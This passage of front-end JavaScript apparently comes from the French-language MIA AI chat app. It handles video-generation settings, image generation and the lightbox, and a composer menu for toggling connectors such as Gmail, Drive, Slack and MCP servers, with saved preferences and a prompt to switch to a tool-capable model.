        defaults: { model, seconds: '4', size: '720x1280', format: 'mp4' },
    };
}

function getVideoCapabilities(toolId) {
    const key = String(toolId || '');
    const tool = videoToolsMap.get(key) || null;
    return videoToolCapabilities[key] || defaultVideoCapabilitiesForTool(tool);
}

function fillVideoSelect(selectEl, options, fallbackValue) {
    if (!selectEl) return '';
    const list = Array.isArray(options) ? options : [];
    selectEl.innerHTML = list.map(opt => {
        const value = String(opt?.value || '');
        const label = String(opt?.label || value);
        return `<option value="${escAttr(value)}">${escHtml(label)}</option>`;
    }).join('');

    const hasFallback = list.some(opt => String(opt?.value || '') === String(fallbackValue || ''));
    if (!hasFallback && fallbackValue) {
        const opt = document.createElement('option');
        opt.value = fallbackValue;
        opt.textContent = fallbackValue;
        selectEl.appendChild(opt);
    }
    if (fallbackValue) {
        selectEl.value = fallbackValue;
    }
    if (!selectEl.value && selectEl.options.length > 0) {
        selectEl.selectedIndex = 0;
    }
    return selectEl.value || '';
}

function closeVideoConfigModal(result) {
    const modal = document.getElementById('videoConfigModal');
    if (modal) modal.style.display = 'none';
    if (activeVideoConfigResolve) {
        const resolve = activeVideoConfigResolve;
        activeVideoConfigResolve = null;
        resolve(result);
    }
}

function bindVideoConfigModal() {
    if (videoConfigModalBound) return;
    videoConfigModalBound = true;

    const modal = document.getElementById('videoConfigModal');
    const form = document.getElementById('videoConfigForm');
    const cancelBtn = document.getElementById('videoConfigCancel');
    if (!modal || !form) return;

    cancelBtn?.addEventListener('click', () => closeVideoConfigModal(null));

    form.addEventListener('submit', e => {
        e.preventDefault();
        const roleRadio = document.querySelector('input[name="video_image_role_radio"]:checked');
        const imageRole = roleRadio?.value || 'none';
        const imageFile = imageRole !== 'none' ? (modal._videoImageFile || null) : null;

        closeVideoConfigModal({
            model: document.getElementById('videoConfigModel')?.value || '',
            seconds: document.getElementById('videoConfigSeconds')?.value || '',
            size: document.getElementById('videoConfigSize')?.value || '',
            format: document.getElementById('videoConfigFormat')?.value || '',
            image: imageFile ? { file: imageFile, role: imageRole } : null,
        });
    });

    modal.addEventListener('click', e => {
        if (e.target === modal) {
            closeVideoConfigModal(null);
        }
    });

    document.addEventListener('keydown', e => {
        if (e.key === 'Escape' && modal.style.display !== 'none') {
            closeVideoConfigModal(null);
        }
    });

    // Gestion de l'image
    const imageSection  = document.getElementById('videoImageSection');
    const imagePicker   = document.getElementById('videoImagePicker');
    const imageInput    = document.getElementById('videoImageInput');
    const imagePreview  = document.getElementById('videoImagePreview');
    const previewImg    = document.getElementById('videoImagePreviewImg');
    const imageClear    = document.getElementById('videoImageClear');
    const imageDropZone = document.getElementById('videoImageDropZone');
    const imageDropLabel= document.getElementById('videoImageDropLabel');

    function applyVideoImage(file) {
        if (!file || !file.type.startsWith('image/')) return;
        const url = URL.createObjectURL(file);
        if (previewImg) previewImg.src = url;
        if (imagePreview) imagePreview.style.display = 'block';
        if (imageDropZone) imageDropZone.style.display = 'none';
        modal._videoImageFile = file;
    }

    function clearVideoImage() {
        if (imageInput) imageInput.value = '';
        if (imagePreview) imagePreview.style.display = 'none';
        if (imageDropZone) imageDropZone.style.display = '';
        if (imageDropLabel) imageDropLabel.textContent = t('Cliquer ou glisser une image ici');
        modal._videoImageFile = null;
    }

    document.querySelectorAll('input[name="video_image_role_radio"]').forEach(radio => {
        radio.addEventListener('change', () => {
            const showPicker = radio.value !== 'none' && radio.checked;
            if (imagePicker) imagePicker.style.display = showPicker ? '' : 'none';
            if (!showPicker) clearVideoImage();
        });
    });

    imageInput?.addEventListener('change', () => {
        const file = imageInput.files?.[0];
        if (file) applyVideoImage(file);
    });

    imageDropZone?.addEventListener('dragover', e => { e.preventDefault(); imageDropZone.style.borderColor = 'var(--accent)'; });
    imageDropZone?.addEventListener('dragleave', () => { imageDropZone.style.borderColor = ''; });
    imageDropZone?.addEventListener('drop', e => {
        e.preventDefault();
        imageDropZone.style.borderColor = '';
        const file = e.dataTransfer.files?.[0];
        if (file) applyVideoImage(file);
    });

    imageClear?.addEventListener('click', e => { e.stopPropagation(); clearVideoImage(); });
}

async function promptVideoSettings(tool) {
    bindVideoConfigModal();
    const modal = document.getElementById('videoConfigModal');
    if (!modal) {
        return {
            model: '',
            seconds: '',
            size: '',
            format: '',
        };
    }

    if (activeVideoConfigResolve) {
        closeVideoConfigModal(null);
    }

    const caps = getVideoCapabilities(tool?.id);
    const defaults = caps.defaults || {};

    const providerInput = document.getElementById('videoConfigProvider');
    const toolName = document.getElementById('videoConfigToolName');
    if (toolName) toolName.textContent = tool?.name || t('Vidéo');
    if (providerInput) providerInput.value = caps.provider_label || caps.provider || '';

    fillVideoSelect(document.getElementById('videoConfigModel'), caps.model_options, defaults.model || '');
    fillVideoSelect(document.getElementById('videoConfigSeconds'), caps.seconds_options, defaults.seconds || '4');
    fillVideoSelect(document.getElementById('videoConfigSize'), caps.size_options, defaults.size || '720x1280');
    fillVideoSelect(document.getElementById('videoConfigFormat'), caps.format_options, defaults.format || 'mp4');

    modal.style.display = 'flex';

    // Affiche ou masque la section image selon les capacités du provider
    const imageSection = document.getElementById('videoImageSection');
    if (imageSection) {
        imageSection.style.display = caps.supports_image_input ? '' : 'none';
    }
    // Réinitialise l'image et le radio au chargement de la modal
    const firstRadio = document.querySelector('input[name="video_image_role_radio"][value="none"]');
    if (firstRadio) { firstRadio.checked = true; firstRadio.dispatchEvent(new Event('change')); }
    const modal2 = document.getElementById('videoConfigModal');
    if (modal2) modal2._videoImageFile = null;

    return await new Promise(resolve => {
        activeVideoConfigResolve = resolve;
    });
}

// ---- Génération d'image ----
async function submitImagine(prompt, toolId) {
    if (!convId()) {
        if (!await createConversation()) return;
    }
    const cid = String(convId());

    // Snapshot des fichiers AVANT clearFiles : pour l'affichage user-side
    // ET pour les transmettre au backend comme image source d'édition.
    const snapshotFiles = [...pendingFiles];

    appendMessage('user', prompt, snapshotFiles);
    msgInput.value = '';
    msgInput.style.height = 'auto';
    sendBtn.disabled = true;
    clearFiles();

    const assistantEl = appendMessage('assistant', '', [], true);
    setJobStatus(assistantEl, t('🎨 Génération en cours… (15–30 s)'));

    const fd = new FormData();
    fd.append('message', prompt);
    if (toolId) fd.append('tool_id', toolId);
    // Toute image attachée est passée au backend comme source d'édition
    // (la 1re image trouvée est utilisée comme base par le modèle).
    snapshotFiles.forEach(f => fd.append('file_tokens[]', f.token));

    await startJob(`/chat/${cid}/imagine`, fd, {
        type: 'image',
        convId: cid,
        el: assistantEl,
        onQuota: () => {
            assistantEl.closest('.message')?.remove();
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        },
        onError: (err) => {
            renderInlineError(assistantEl, {
                kind: 'generic',
                title: t('Génération impossible'),
                message: err && err.message ? err.message : t('L\'image n\'a pas pu être générée. Réessayez.'),
            });
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        },
    });
}

// Compatibilité : no-op (les outils sont indépendants du LLM sélectionné)
function updateImageToggle(llmKey) {}

// ---- Lightbox image (zoom au clic) ----
// Clic sur une image d'un message (générée ou jointe) → ouverture plein écran.
// Init différée : le markup #imageLightbox est placé après ce script dans le
// DOM, il n'existe donc pas encore au moment du parse → on attend DOM ready.
(function () {
    function initImageLightbox() {
        const lb      = document.getElementById('imageLightbox');
        const lbImg   = document.getElementById('imageLightboxImg');
        const lbClose = document.getElementById('imageLightboxClose');
        const msgs    = document.getElementById('chatMessages');
        if (!lb || !lbImg || !msgs) return;

        function openLightbox(src, alt) {
            lbImg.src = src;
            lbImg.alt = alt || '';
            lb.style.display = 'flex';
            document.body.classList.add('lightbox-open');
        }
        function closeLightbox() {
            lb.style.display = 'none';
            lbImg.removeAttribute('src');
            document.body.classList.remove('lightbox-open');
        }

        msgs.addEventListener('click', e => {
            const img = e.target.closest('.md-render img, img.msg-image');
            if (!img) return;
            // Exclut avatars, logos de badge LLM, etc.
            if (img.closest('.msg-avatar, .msg-llm-badge, .web-sources')) return;
            // Image d'une fiche illustrée : sa légende mène à la page d'origine.
            if (img.closest('.web-fiche')) return;
            openLightbox(img.currentSrc || img.src, img.alt);
        });

        // Clic n'importe où (fond ou image) ferme la lightbox.
        lb.addEventListener('click', closeLightbox);
        lbClose?.addEventListener('click', closeLightbox);
        document.addEventListener('keydown', e => {
            if (e.key === 'Escape' && lb.style.display === 'flex') closeLightbox();
        });
    }

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', initImageLightbox);
    } else {
        initImageLightbox();
    }
})();

// ---- Menu « + » du composer (fichiers, options, outils) ----
(function () {
    const btn   = document.getElementById('plusMenuBtn');
    const panel = document.getElementById('plusMenuPanel');
    if (!btn || !panel) return;

    const open  = () => { panel.hidden = false; window.fitComposerPopover(panel); btn.setAttribute('aria-expanded', 'true'); };
    const close = () => { panel.hidden = true;  btn.setAttribute('aria-expanded', 'false'); };
    // Exposé pour l'exclusion mutuelle depuis les autres pickers du composer
    window.closePlusMenu = close;

    btn.addEventListener('click', e => {
        e.stopPropagation();
        window.closeComposerPopovers('plus');
        // Le volet « Connecteurs » repart replié à CHAQUE ouverture du menu
        // (décision produit) ; seule la puce des connecteurs l'ouvre déplié.
        if (panel.hidden) { setFold(false); open(); } else { close(); }
    });
    document.addEventListener('click', e => { if (!e.target.closest('#plusMenu')) close(); });
    document.addEventListener('keydown', e => { if (e.key === 'Escape') close(); });
    // Fermeture au changement de LARGEUR seulement : clavier virtuel et barre
    // d'adresse ne changent que la hauteur (Android, Firefox, application
    // Android : `resize` dès que le clavier se ferme) — le menu se refermerait
    // à l'instant où le tap sur « + » l'ouvre. Même règle que le sélecteur de
    // langue et le menu du compte (user-menu.js).
    let lastWidth = window.innerWidth;
    window.addEventListener('resize', () => {
        if (window.innerWidth === lastWidth) return;
        lastWidth = window.innerWidth;
        close();
    });

    // Activation souris + clavier (Enter / Espace) d'un item du menu
    const bindActivate = (el, fn) => {
        if (!el) return;
        el.addEventListener('click', fn);
        el.addEventListener('keydown', e => {
            if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); fn(); }
        });
    };

    // Ajout de fichiers / photos : les inputs cachés restent dans le DOM
    bindActivate(document.getElementById('plusMenuAddFiles'), () => { close(); fileInput?.click(); });
    bindActivate(document.getElementById('plusMenuTakePhoto'), () => { close(); document.getElementById('cameraInput')?.click(); });

    // Options : #webAccessToggle et #driveAccessToggle font foi (lus à
    // l'envoi). Les sources allumées (Internet compris) se lisent dans la
    // puce à côté du « + » (syncConnectorSummary) ; le point ambre du « + »
    // ne signale plus qu'une connexion à reconnecter.
    const webToggle      = document.getElementById('webAccessToggle');
    const driveToggle    = document.getElementById('driveAccessToggle');
    const gmailToggle    = document.getElementById('gmailAccessToggle');
    const calendarToggle = document.getElementById('calendarAccessToggle');
    const tasksToggle    = document.getElementById('tasksAccessToggle');
    const outlookToggle  = document.getElementById('outlookAccessToggle');
    const msCalendarToggle = document.getElementById('mscalendarAccessToggle');
    const msTodoToggle   = document.getElementById('mstodoAccessToggle');
    const teamsToggle    = document.getElementById('teamsAccessToggle');
    const sharepointToggle = document.getElementById('sharepointAccessToggle');
    const slackToggle    = document.getElementById('slackAccessToggle');
    // « Laisser MIA choisir » : traité comme un connecteur (persistance, garde
    // de modèle compatible, clic sur la ligne) — il ne charge rien lui-même.
    const autoToggle     = document.getElementById('connectorsAutoToggle');
    const optionsDot  = document.getElementById('plusMenuDot');
    // Lignes de connecteur dont la connexion a EXPIRÉ (jeton révoqué par le
    // fournisseur, data-reason="reconnect") : état posé par le serveur, il ne
    // change pas sans rechargement. Elles allument aussi le point ambre du
    // « + » — c'est dans ce menu que la ligne mène à la reconnexion.
    const reconnectRows = Array.from(panel.querySelectorAll('.plus-menu-row[data-reason="reconnect"]'));

    // Persistance du choix de connecteurs : un connecteur activé par
    // l'utilisateur le reste (rechargement, changement de conversation,
    // nouvelle conversation). Clé par utilisateur — sur un navigateur partagé
    // le choix d'un compte ne fuite pas sur un autre.
    const CONNECTOR_PREFS_KEY = 'connectorPrefs:' + (window.CURRENT_USER_ID ?? 'anon');
    const connectorToggles = {
        web:      webToggle,
        drive:    driveToggle,
        gmail:    gmailToggle,
        calendar: calendarToggle,
        tasks:    tasksToggle,
        outlook:  outlookToggle,
        mscalendar: msCalendarToggle,
        mstodo:   msTodoToggle,
        teams:    teamsToggle,
        sharepoint: sharepointToggle,
        slack:    slackToggle,
        auto:     autoToggle,
    };
    // Connecteurs MCP personnalisés : une entrée par serveur (« mcp:<id> »),
    // même mémoire, même restauration, même garde de modèle que les autres.
    const mcpToggles = Array.from(document.querySelectorAll('input[data-mcp-id]'));
    mcpToggles.forEach(i => { connectorToggles['mcp:' + i.dataset.mcpId] = i; });
    // Vrai pendant une restauration ou une coupure forcée par le modèle : ces
    // bascules ne viennent pas de l'utilisateur, elles ne doivent rien écraser.
    let persistPaused = false;
    let connectorPrefs = {};
    try { connectorPrefs = JSON.parse(localStorage.getItem(CONNECTOR_PREFS_KEY) || '{}') || {}; }
    catch { connectorPrefs = {}; }
    // Règle par défaut et rangement : connector-prefs.js (module pur). Un
    // connecteur MCP de l'organisation est ALLUMÉ tant que la personne ne l'a
    // pas éteint ; les « éteint » rangés par la règle d'avant (écrits sans
    // geste) sont oubliés une fois.
    const CP = window.MiaConnectorPrefs;
    try {
        const migrated = CP.migrate(connectorPrefs, Number(localStorage.getItem(CONNECTOR_PREFS_KEY + ':v') || 0));
        connectorPrefs = migrated.prefs;
        if (migrated.changed) {
            localStorage.setItem(CONNECTOR_PREFS_KEY, JSON.stringify(connectorPrefs));
            localStorage.setItem(CONNECTOR_PREFS_KEY + ':v', String(CP.VERSION));
        }
    } catch { /* navigation privée : la règle s'applique pour cette page */ }
    const saveConnectorPrefs = (ev) => {
        if (persistPaused) return;
        // Un toggle indisponible (connecteur non connecté) ne reflète pas une
        // intention : on garde l'ancien choix. Un connecteur MCP n'est écrit
        // que s'il est celui qu'on vient de toucher (sinon un « éteint » jamais
        // choisi serait rangé, et la règle par défaut ne jouerait plus).
        const states = {};
        let changed = '';
        Object.entries(connectorToggles).forEach(([name, t]) => {
            if (!t) return;
            states[name] = { checked: !!t.checked, disabled: !!t.disabled };
            if (ev && ev.target === t) changed = name;
        });
        connectorPrefs = CP.toSave(connectorPrefs, states, changed);
        try { localStorage.setItem(CONNECTOR_PREFS_KEY, JSON.stringify(connectorPrefs)); }
        catch { /* quota plein ou navigation privée : pas de persistance, tant pis */ }
    };
    // Connecteur RELIÉ depuis le dernier affichage du chat (le serveur ne le
    // dit qu'une fois, cf. ConnectorRegistry::takeJustConnected) : relier un
    // service, c'est vouloir s'en servir — il devient une préférence
    // « allumé », que la restauration ci-dessous applique avec ses garde-fous
    // (ligne indisponible ignorée ; modèle sans outils : allumage différé au
    // retour d'un modèle compatible). Écrite directement : saveConnectorPrefs
    // relirait les interrupteurs, encore éteints à ce stade. L'éteindre
    // ensuite est un choix comme un autre, mémorisé comme d'habitude.
    const justConnected = (Array.isArray(window.CONNECTORS_JUST_CONNECTED) ? window.CONNECTORS_JUST_CONNECTED : [])
        .filter(name => name !== 'web' && name !== 'auto' && connectorToggles[name]);
    if (justConnected.length) {
        justConnected.forEach(name => { connectorPrefs[name] = true; });
        try { localStorage.setItem(CONNECTOR_PREFS_KEY, JSON.stringify(connectorPrefs)); }
        catch { /* navigation privée : allumé pour cette page seulement */ }
    }
    // Restauration : jamais sur une ligne indisponible.
    const restoreConnectorToggle = (name) => {
        const bascule = connectorToggles[name];
        const wanted  = CP.effective(connectorPrefs, name);
        if (!bascule || typeof wanted !== 'boolean') return;
        if (bascule.disabled || bascule.checked === wanted) return;
        persistPaused = true;
        bascule.checked = wanted;
        bascule.dispatchEvent(new Event('change'));
        persistPaused = false;
    };

    const syncOptionIndicators = () => {
        // Ligne Internet absente = connecteur masqué par l'admin : ce n'est pas
        // un écart au défaut, sinon le point ambre serait allumé en permanence
        // et le titre annoncerait une option que personne ne peut rétablir.
        const webOn      = !webToggle || !!webToggle.checked;
        const driveOn    = !!driveToggle?.checked;
        const gmailOn    = !!gmailToggle?.checked;
        const calendarOn = !!calendarToggle?.checked;
        const tasksOn    = !!tasksToggle?.checked;
        const outlookOn  = !!outlookToggle?.checked;
        const msCalOn    = !!msCalendarToggle?.checked;
        const msTodoOn   = !!msTodoToggle?.checked;
        const teamsOn    = !!teamsToggle?.checked;
        const sharepointOn = !!sharepointToggle?.checked;
        const slackOn    = !!slackToggle?.checked;
        const autoOn     = !!autoToggle?.checked;
        // Point ambre : une connexion à reconnecter, rien d'autre. Internet
        // coupé ne l'allume plus : les sources allumées — Recherche Internet
        // en tête, puis les connecteurs et « Laisser MIA choisir » — ont leur
        // propre témoin à côté du « + », la puce (syncConnectorSummary) ; une
        // source coupée en sort, simplement.
        if (optionsDot) optionsDot.hidden = reconnectRows.length === 0;
        const notes = [];
        if (!webOn)      notes.push(t('Recherche Internet désactivée'));
        if (driveOn)     notes.push(t('Google Drive activé'));
        if (gmailOn)     notes.push(t('Gmail activé'));
        if (calendarOn)  notes.push(t('Agenda activé'));
        if (tasksOn)     notes.push(t('Tâches activées'));
        if (outlookOn)   notes.push(t('Outlook activé'));
        if (msCalOn)     notes.push(t('Agenda Outlook activé'));
        if (msTodoOn)    notes.push(t('Microsoft To Do activé'));
        if (teamsOn)     notes.push(t('Teams activé'));
        if (sharepointOn) notes.push(t('SharePoint activé'));
        if (slackOn)     notes.push(t('Slack activé'));
        if (autoOn)      notes.push(t('MIA choisit ses connecteurs'));
        mcpToggles.filter(i => i.checked).forEach(i => notes.push(t('{service} activé', { service: i.closest('.plus-menu-row')?.dataset.label || '' })));
        reconnectRows.forEach(row => notes.push(t('{service} à reconnecter', { service: row.dataset.service || row.dataset.label || '' })));
        btn.title = t('Fichiers, outils et connecteurs') + (notes.length ? ' — ' + notes.join(', ') : '');
        syncConnectorSummary();
    };

    // ---- Volet « Connecteurs » : replié à chaque ouverture du menu ----
    // Replié, son en-tête dit l'essentiel : combien de connecteurs sont allumés
    // et lesquels (logos). Menu fermé, les mêmes logos s'affichent à côté du
    // « + » (#connectorsChip) — un clic y rouvre le menu sur le volet déplié.
    // Tout se lit dans les interrupteurs : aucun état en double à tenir.
    const foldBtn   = document.getElementById('plusMenuFoldBtn');
    const foldBody  = document.getElementById('plusMenuFoldBody');
    const foldCount = document.getElementById('plusMenuFoldCount');
    const foldLogos = document.getElementById('plusMenuFoldLogos');
    const connChip  = document.getElementById('connectorsChip');
    const MAX_SUMMARY_LOGOS = 3;
    // Aucun état retenu : replié par défaut, à chaque ouverture du menu.
    const setFold = (unfold) => {
        if (!foldBtn || !foldBody) return;
        foldBody.hidden = !unfold;
        foldBtn.setAttribute('aria-expanded', unfold ? 'true' : 'false');
    };
    // Volet déplié : on fait défiler LE PANNEAU (jamais scrollIntoView, qui
    // ferait aussi défiler la rangée d'actions du composer, sur téléphone)
    // pour que le bas du volet soit visible. Pixels d'écran ramenés à la
    // taille d'affichage (miaUiZoom).
    const revealFold = () => {
        if (!foldBody || foldBody.hidden) return;
        const over = foldBody.getBoundingClientRect().bottom - panel.getBoundingClientRect().bottom;
        if (over > 0) panel.scrollTop += over / (window.miaUiZoom?.() || 1) + 4;
    };
    setFold(false);
    // Ménage : la version 1.5.1.13 retenait l'état du volet par appareil.
    try { localStorage.removeItem('plusMenuFold:' + (window.CURRENT_USER_ID ?? 'anon')); } catch { /* rien à nettoyer */ }
    foldBtn?.addEventListener('click', () => {
        setFold(foldBody.hidden);
        revealFold();
    });

    // Recherche Internet : la ligne du menu (absente du DOM quand l'admin l'a
    // masquée) fournit son globe et son nom traduit — aucune copie à tenir.
    const webRow = document.getElementById('plusMenuWebRow');
    function syncConnectorSummary() {
        const rows   = foldBody ? Array.from(foldBody.querySelectorAll('.plus-menu-row[data-connector]'))
            .filter(r => r.dataset.disabled !== '1' && r.dataset.connector !== 'auto') : [];
        const on     = rows.filter(r => r.querySelector('input[type="checkbox"]')?.checked);
        const autoOn = !!autoToggle?.checked;
        // Allumée ET proposée : un connecteur web masqué par l'admin n'a ni
        // ligne ni interrupteur, il n'apparaît jamais dans la puce.
        const webOn  = !!(webRow && webToggle && webToggle.checked);
        if (foldCount) {
            foldCount.textContent = rows.length === 0 ? ''
                : on.length > 0 ? t('{n} sur {total}', { n: on.length, total: rows.length })
                : window.tn(rows.length, '{n} relié', '{n} reliés');
        }
        // Logos : ceux des lignes, recopiés (une seule source d'image) ;
        // l'étincelle de « Laisser MIA choisir » en tête quand il est allumé.
        const pieces = [];
        if (autoOn) {
            const spark = document.querySelector('#plusMenuAutoRow .plus-menu-icon svg');
            if (spark) pieces.push(spark.cloneNode(true));
        }
        on.slice(0, MAX_SUMMARY_LOGOS).forEach(r => {
            const img = r.querySelector('.plus-menu-icon img');
            if (img) { const copie = img.cloneNode(true); copie.alt = ''; pieces.push(copie); }
        });
        const extra = on.length - MAX_SUMMARY_LOGOS;
        // La puce dit TOUTES les sources allumées : le globe de la Recherche
        // Internet en tête (le volet, lui, ne résume que les connecteurs).
        const chipPieces = pieces.slice();
        if (webOn) {
            const globe = webRow.querySelector('.plus-menu-icon svg');
            if (globe) {
                const copie = globe.cloneNode(true);
                copie.classList.add('composer-sources-web');
                copie.setAttribute('aria-hidden', 'true');
                chipPieces.unshift(copie);
            }
        }
        if (foldLogos) {
            foldLogos.replaceChildren(...pieces.map(p => {
                const tuile = document.createElement('span');
                tuile.appendChild(p.cloneNode(true));
                return tuile;
            }));
            if (extra > 0) {
                const plus = document.createElement('span');
                plus.className = 'plus-menu-fold-more';
                plus.textContent = '+' + extra;
                foldLogos.appendChild(plus);
            }
        }
        if (!connChip) return;
        connChip.hidden = chipPieces.length === 0;
        connChip.replaceChildren(...chipPieces);
        if (extra > 0) {
            const plus = document.createElement('span');
            plus.className = 'composer-connectors-more';
            plus.textContent = '+' + extra;
            connChip.append(plus);
        }
        // Téléphone (main.css) : jusqu'à 768 px la puce ne garde que son
        // premier logo et compte les autres ; sous 480 px elle cède la place à
        // un compte sur le « + ». Jamais elle ne pousse les boutons assistants
        // et bases hors de la rangée. Le globe compte comme une source.
        const others = chipPieces.length - 1 + Math.max(extra, 0);
        if (others > 0) connChip.dataset.more = '+' + others;
        else delete connChip.dataset.more;
        if (chipPieces.length > 0) btn.dataset.count = String(chipPieces.length + Math.max(extra, 0));
        else delete btn.dataset.count;
        const noms = on.map(r => r.dataset.service || r.dataset.label || '');
        if (autoOn) noms.unshift(t('Laisser MIA choisir'));
        if (webOn) noms.unshift((webRow.querySelector('.plus-menu-info strong')?.textContent || '').trim());
        const libelle = t('Sources actives : {liste}', { liste: noms.filter(Boolean).join(', ') });
        connChip.title = libelle;
        connChip.setAttribute('aria-label', libelle + ' — ' + t('ouvrir le menu'));
    }
    connChip?.addEventListener('click', e => {
        // Hors de #plusMenu : sans stopPropagation, l'écouteur de fermeture
        // du document refermerait aussitôt le menu ouvert ici.
        e.stopPropagation();
        window.closeComposerPopovers('plus');
        // Volet déplié sur les connecteurs (setFold ne fait rien sans volet :
        // Internet seul ouvre le menu tel quel, la ligne est en tête).
        setFold(true);
        open();
        revealFold();
    });

    // ---- Connecteurs : toujours visibles, bascule de modèle validée ----
    // Une ligne de connecteur n'est rendue que si l'admin a configuré la
    // source (sinon absente du DOM). Elle reste TOUJOURS activable, même si le
    // modèle courant ne sait pas piloter le function-calling : dans ce cas
    // l'activation ouvre une modale qui propose les modèles compatibles, et
    // c'est l'utilisateur qui valide la bascule. Refuser est un choix valide
    // (le connecteur reste éteint, le modèle inchangé).
    const connectorRows = [
        { name: 'drive',    row: document.getElementById('plusMenuDriveRow'),    toggle: driveToggle },
        { name: 'gmail',    row: document.getElementById('plusMenuGmailRow'),    toggle: gmailToggle },
        { name: 'calendar', row: document.getElementById('plusMenuCalendarRow'), toggle: calendarToggle },
        { name: 'tasks',    row: document.getElementById('plusMenuTasksRow'),    toggle: tasksToggle },
        { name: 'outlook',  row: document.getElementById('plusMenuOutlookRow'),  toggle: outlookToggle },
        { name: 'mscalendar', row: document.getElementById('plusMenuMsCalendarRow'), toggle: msCalendarToggle },
        { name: 'mstodo',   row: document.getElementById('plusMenuMsTodoRow'),    toggle: msTodoToggle },
        { name: 'teams',    row: document.getElementById('plusMenuTeamsRow'),     toggle: teamsToggle },
        { name: 'sharepoint', row: document.getElementById('plusMenuSharePointRow'), toggle: sharepointToggle },
        { name: 'slack',    row: document.getElementById('plusMenuSlackRow'),     toggle: slackToggle },
        { name: 'auto',     row: document.getElementById('plusMenuAutoRow'),      toggle: autoToggle },
        ...mcpToggles.map(i => ({ name: 'mcp:' + i.dataset.mcpId, row: i.closest('.plus-menu-row'), toggle: i })),
    ].filter(c => c.row && c.toggle);
    connectorRows.forEach(c => {
        c.row.dataset.baseTitle = c.row.title;
        c.row.dataset.baseHint  = c.row.querySelector('.plus-menu-hint')?.textContent || '';
    });

    const modelSupportsTools = () => !!window.LLM_INFO?.[llmSelect?.value]?.tool_use;
    // Modèles à la fois autorisés pour ce compte (la liste du picker est déjà
    // filtrée par groupe) et capables de piloter les connecteurs.
    const connectorCapableLlms = () =>
        Array.from(document.querySelectorAll('#llmPickerList .llm-picker-item[data-value]'))
            .filter(i => !!window.LLM_INFO?.[i.dataset.value]?.tool_use);

    const llmModal       = document.getElementById('connectorLlmModal');
    const llmModalMsg    = document.getElementById('connectorLlmMsg');
    const llmModalList   = document.getElementById('connectorLlmList');
    const llmModalOk     = document.getElementById('connectorLlmConfirm');
    const llmModalCancel = document.getElementById('connectorLlmCancel');
    let pendingConnector = null;  // toggle à allumer une fois le modèle basculé
    let pickedLlm        = '';

    const closeLlmModal = () => {
        if (llmModal) llmModal.style.display = 'none';
        pendingConnector = null;
        pickedLlm = '';
    };

    function openConnectorLlmModal(toggle, label) {
        if (!llmModal) return;
        // Le clic vient d'une ligne du menu « + » : le listener global de
        // fermeture ne se déclenche pas (cible interne à #plusMenu). Sans ça
        // le panneau resterait ouvert PAR-DESSUS la modale.
        close();
        pendingConnector = toggle;
        pickedLlm = '';
        llmModalList.innerHTML = '';
        llmModalOk.disabled = true;
        const currentLabel = window.LLM_INFO?.[llmSelect?.value]?.label || t('Le modèle actuel');
        // Conversation portée par un assistant : le modèle est imposé, aucune
        // bascule n'est possible depuis le chat.
        const options = window.PROFILE_LOCKED_LLM ? [] : connectorCapableLlms();

        if (window.PROFILE_LOCKED_LLM) {
            llmModalMsg.textContent = t('« {outil} » a besoin d\'un modèle capable de piloter les connecteurs. ', { outil: label })
                + t('Cette conversation utilise un assistant dont le modèle ({modele}) est imposé et ne sait pas le faire. ', { modele: currentLabel })
                + t("Ouvrez une conversation sans assistant, ou demandez à un administrateur de changer le modèle de l'assistant.");
        } else if (options.length === 0) {
            llmModalMsg.textContent = t('« {outil} » a besoin d\'un modèle capable de piloter les connecteurs, ', { outil: label })
                + t('et aucun modèle disponible pour votre compte ne sait le faire. Contactez un administrateur.');
        } else {
            llmModalMsg.textContent = t('{modele} ne sait pas piloter les connecteurs. ', { modele: currentLabel })
                + t('Choisissez un modèle compatible pour activer « {outil} » — il sera utilisé pour la suite de la conversation.', { outil: label });
            options.forEach(src => {
                const li = document.createElement('li');
                li.className = 'llm-picker-item modal-llm-item';
                li.dataset.value = src.dataset.value;
                const img = document.createElement('img');
                img.className = 'llm-icon';
                img.src = src.dataset.logo || '';
                img.alt = '';
                const span = document.createElement('span');
                span.className = 'llm-picker-item-label';
                span.textContent = src.dataset.label || src.dataset.value;
                li.append(img, span);
                li.addEventListener('click', () => {
                    llmModalList.querySelectorAll('.modal-llm-item').forEach(i => i.classList.remove('active'));
                    li.classList.add('active');
                    pickedLlm = li.dataset.value;
                    llmModalOk.disabled = false;
                });
                llmModalList.appendChild(li);
            });
        }
        const hasChoice = options.length > 0;
        llmModalList.hidden = !hasChoice;
        llmModalOk.hidden   = !hasChoice;
        llmModalCancel.textContent = hasChoice ? t('Garder ce modèle') : t('Fermer');
        llmModal.style.display = 'flex';
    }

    llmModalOk?.addEventListener('click', () => {
        const toggle = pendingConnector;
        const value  = pickedLlm;
        closeLlmModal();
        if (!toggle || !value || !window.applyLlmChoice?.(value)) return;
        // Modèle compatible : le connecteur demandé s'allume pour de bon.
        if (!toggle.checked) {
            toggle.checked = true;
            toggle.dispatchEvent(new Event('change'));
        }
    });
    llmModalCancel?.addEventListener('click', closeLlmModal);
    llmModal?.addEventListener('click', e => { if (e.target === llmModal) closeLlmModal(); });
    document.addEventListener('keydown', e => {
        if (e.key === 'Escape' && llmModal?.style.display === 'flex') closeLlmModal();
    });

    // Garde d'activation — enregistrée AVANT les listeners d'indicateurs et de
    // persistance : le connecteur est remis à zéro dans le même évènement, donc
    // ni le point ambre ni le préréglage ne voient un état allumé illusoire.
    connectorRows.forEach(c => {
        c.toggle.addEventListener('change', () => {
            if (!c.toggle.checked || modelSupportsTools()) return;
            // Restauration automatique d'un préréglage (persistPaused) : refus
            // silencieux, le connecteur reviendra sur un modèle compatible.
            const silent = persistPaused;
            c.toggle.checked = false;
            if (!silent) openConnectorLlmModal(c.toggle, c.row.dataset.label || t('Ce connecteur'));
        });
    });

    webToggle?.addEventListener('change', syncOptionIndicators);
    driveToggle?.addEventListener('change', syncOptionIndicators);
    gmailToggle?.addEventListener('change', syncOptionIndicators);
    calendarToggle?.addEventListener('change', syncOptionIndicators);
    tasksToggle?.addEventListener('change', syncOptionIndicators);
    [outlookToggle, msCalendarToggle, msTodoToggle, teamsToggle, sharepointToggle, slackToggle, autoToggle, ...mcpToggles].forEach(b => b?.addEventListener('change', syncOptionIndicators));
    Object.values(connectorToggles).forEach(bascule => bascule?.addEventListener('change', saveConnectorPrefs));
    Object.keys(connectorToggles).forEach(restoreConnectorToggle);
    syncOptionIndicators();
